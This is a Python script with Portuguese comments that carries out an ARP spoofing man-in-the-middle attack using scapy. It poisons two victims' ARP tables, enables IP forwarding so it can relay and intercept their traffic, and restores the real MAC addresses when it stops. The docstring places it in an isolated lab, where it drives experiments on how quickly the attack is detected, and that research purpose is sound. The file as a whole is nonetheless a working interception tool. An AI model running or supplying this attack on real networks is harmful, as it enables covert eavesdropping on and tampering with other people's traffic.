#!/usr/bin/env python3
"""Ataque ARP spoofing (MitM) headless -- APENAS para o laboratorio isolado.

Coloca esta maquina no meio da comunicacao entre duas vitimas da mesma rede
local, envenenando as tabelas ARP de ambas, e reencaminha o trafego para as
vitimas nao notarem. Ao parar (Ctrl+C ou fim de --duration) repoe os MACs reais.

Diferencas face a versao das VMs (../../Downloads/ataque_arp.py), para os testes:
  - interface eth0 (Docker) parametrizavel;
  - TAXA de envio configuravel (--rate pacotes/segundo por alvo): controla o
    lambda do modelo de deteccao P_det(t)=1-e^(-lambda*t) do relatorio;
  - DURACAO configuravel (--duration) para automatizar os ensaios;
  - MARCADOR de inicio (--marker): escreve o timestamp de arranque do ataque,
    usado para calcular o tempo ate a deteccao.

Correr como root:
    python3 ataque.py --iface eth0 --targets 172.20.0.4,172.20.0.3 \
        --rate 2 --duration 30 --marker /lab/resultados/ataque.txt
"""
import argparse
import subprocess
import sys
import time

from scapy.all import ARP, Ether, sendp, srp


def get_mac(ip, iface):
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 timeout=3, iface=iface, verbose=0)
    for _, reply in ans:
        return reply.hwsrc
    return None


def spoof(target_ip, target_mac, impersonated_ip, iface):
    """Diz ao 'target' que o 'impersonated_ip' tem o NOSSO MAC (mentira).

    Enviado na camada 2 (sendp + Ether) directamente para o MAC do alvo: e a
    forma fiavel de injectar a resposta ARP forjada (o envio na camada 3 com
    send() nao e adequado para pacotes ARP)."""
    sendp(Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac,
                                      psrc=impersonated_ip),
          iface=iface, verbose=0)


def restore(ip1, mac1, ip2, mac2, iface):
    """Repoe os MACs verdadeiros, enviando respostas ARP correctas (camada 2)."""
    for _ in range(5):
        sendp(Ether(dst=mac1) / ARP(op=2, pdst=ip1, hwdst=mac1,
                                    psrc=ip2, hwsrc=mac2),
              iface=iface, verbose=0)
        sendp(Ether(dst=mac2) / ARP(op=2, pdst=ip2, hwdst=mac2,
                                    psrc=ip1, hwsrc=mac1),
              iface=iface, verbose=0)


def main():
    p = argparse.ArgumentParser(description="Ataque ARP spoofing headless")
    p.add_argument("--iface", default="eth0")
    p.add_argument("--targets", required=True,
                   help="dois IP separados por virgula: vitima1,vitima2")
    p.add_argument("--rate", type=float, default=2.0,
                   help="pacotes falsificados por segundo e por alvo (lambda)")
    p.add_argument("--duration", type=float, default=30.0,
                   help="duracao do ataque em segundos (0 = infinito)")
    p.add_argument("--marker", help="ficheiro onde escrever o instante de inicio")
    args = p.parse_args()

    ip1, ip2 = [t.strip() for t in args.targets.split(",")]
    print(f"[*] A obter os MACs reais de {ip1} e {ip2}...")
    mac1 = get_mac(ip1, args.iface)
    mac2 = get_mac(ip2, args.iface)
    if not mac1 or not mac2:
        print("[!] Nao obtive os MACs. Confirma os IP e a interface.", file=sys.stderr)
        sys.exit(1)
    print(f"[*] {ip1} = {mac1}")
    print(f"[*] {ip2} = {mac2}")

    subprocess.run("sysctl -w net.ipv4.ip_forward=1", shell=True,
                   capture_output=True, text=True)

    t_start = time.time()
    if args.marker:
        with open(args.marker, "w") as fh:
            fh.write(f"{t_start:.3f}\n")
    print(f"[*] Ataque iniciado (rate={args.rate}/s, duration={args.duration}s). "
          "Ctrl+C para parar.")

    intervalo = 1.0 / args.rate if args.rate > 0 else 0
    try:
        while True:
            spoof(ip1, mac1, ip2, args.iface)   # a vitima1: "a vitima2 sou eu"
            spoof(ip2, mac2, ip1, args.iface)   # a vitima2: "a vitima1 sou eu"
            if args.duration and (time.time() - t_start) >= args.duration:
                break
            time.sleep(intervalo)
    except KeyboardInterrupt:
        pass
    finally:
        print("\n[*] A repor os MACs reais...")
        restore(ip1, mac1, ip2, mac2, args.iface)
        subprocess.run("sysctl -w net.ipv4.ip_forward=0", shell=True,
                       capture_output=True, text=True)
        print("[*] Ataque terminado e rede reposta.")


if __name__ == "__main__":
    main()
